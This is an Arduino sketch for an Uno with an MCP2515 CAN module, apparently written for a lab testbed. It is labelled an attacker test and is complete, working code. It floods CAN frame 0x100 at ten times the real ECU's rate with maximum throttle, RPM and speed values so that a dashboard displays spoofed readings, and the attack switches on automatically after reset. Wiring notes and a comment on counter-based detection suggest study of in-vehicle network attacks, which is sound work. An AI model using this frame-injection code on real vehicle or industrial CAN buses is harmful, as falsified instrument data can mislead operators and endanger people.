/*
  ATTACKER TEST - Arduino Uno + MCP2515 (8 MHz crystal), 500 kbit/s
  Spoofing attack: floods frame 0x100 with MAX values
      throttle = 100 %, rpm = 6000, speed = 120 km/h
  The real ECU sends 0x100 every 20 ms; the attacker sends it every 2 ms,
  so the dashboard (which shows the last 0x100 it received) displays MAX speed.

  Serial Monitor 115200, "No line ending":
     1 = attack ON      0 = attack OFF
  The attack starts ON automatically 3 s after reset.

  Wiring (MCP2515 -> Uno): VCC 5V, GND GND, CS D10, SI D11, SO D12, SCK D13
                           INT not used (frames are polled) -> leave unconnected
  Bus: MCP2515 H -> CANH, L -> CANL, GND shared with the other boards.
       Remove the J1 120-ohm jumper unless the Uno is at one END of the bus.
  Library: mcp_can (coryjfowler)
*/

#include <SPI.h>
#include <mcp_can.h>

#define CRYSTAL MCP_8MHZ          // change to MCP_16MHZ if your module's crystal says 16.000

const uint8_t PIN_CS  = 10;
const uint8_t PIN_LED = LED_BUILTIN;   // D13 is SCK, so the on-board LED flickers with SPI traffic

const unsigned long SPOOF_ID     = 0x100;
const unsigned long SPOOF_PERIOD = 2;   // ms  (10x faster than the real ECU)

MCP_CAN CAN(PIN_CS);

bool attackOn = false;
unsigned long tSend = 0, tStatus = 0, startAt = 0;
unsigned long sentOk = 0, sentFail = 0, rxCount = 0, lastRxId = 0;
uint8_t counter = 0;

void setup() {
  Serial.begin(115200);
  while (CAN.begin(MCP_ANY, CAN_500KBPS, CRYSTAL) != CAN_OK) {
    Serial.println("MCP2515 init FAILED - check wiring / crystal (8 or 16 MHz). Retrying...");
    delay(1000);
  }
  CAN.setMode(MCP_NORMAL);
  Serial.println("=== ATTACKER (Uno + MCP2515) ready, 500 kbit/s ===");
  Serial.println("Spoof 0x100: throttle=100% rpm=6000 speed=120 km/h");
  Serial.println("Commands: 1 = attack ON, 0 = attack OFF. Auto ON in 3 s...");
  startAt = millis() + 3000;
}

void loop() {
  unsigned long now = millis();

  if (startAt && now >= startAt) { startAt = 0; attackOn = true; Serial.println(">>> ATTACK ON <<<"); }

  while (Serial.available()) {
    char c = Serial.read();
    if (c == '1') { attackOn = true;  startAt = 0; Serial.println(">>> ATTACK ON <<<");  }
    if (c == '0') { attackOn = false; startAt = 0; Serial.println(">>> ATTACK OFF <<<"); }
  }

  if (attackOn && now - tSend >= SPOOF_PERIOD) {
    tSend = now;
    uint16_t rpm = 6000;
    byte d[8] = {0};
    d[0] = 100;          // throttle %
    d[1] = rpm >> 8;     // rpm high
    d[2] = rpm & 0xFF;   // rpm low
    d[3] = 120;          // speed km/h
    d[7] = counter++;    // own counter (the dashboard will see counter jumps = detection)
    if (CAN.sendMsgBuf(SPOOF_ID, 0, 8, d) == CAN_OK) sentOk++; else sentFail++;
  }

  // Drain anything received so the RX buffers never block
  while (CAN.checkReceive() == CAN_MSGAVAIL) {
    unsigned long id; byte len; byte buf[8];
    CAN.readMsgBuf(&id, &len, buf);
    rxCount++; lastRxId = id;
  }

  if (now - tStatus >= 1000) {
    tStatus = now;
    Serial.print(attackOn ? "ATTACK ON " : "attack off");
    Serial.print("  sentOk="); Serial.print(sentOk);
    Serial.print("  sentFail="); Serial.print(sentFail);
    Serial.print("  TEC="); Serial.print(CAN.errorCountTX());
    Serial.print("  REC="); Serial.print(CAN.errorCountRX());
    Serial.print("  rx="); Serial.print(rxCount);
    Serial.print("  lastRxId=0x"); Serial.println(lastRxId, HEX);
  }
}
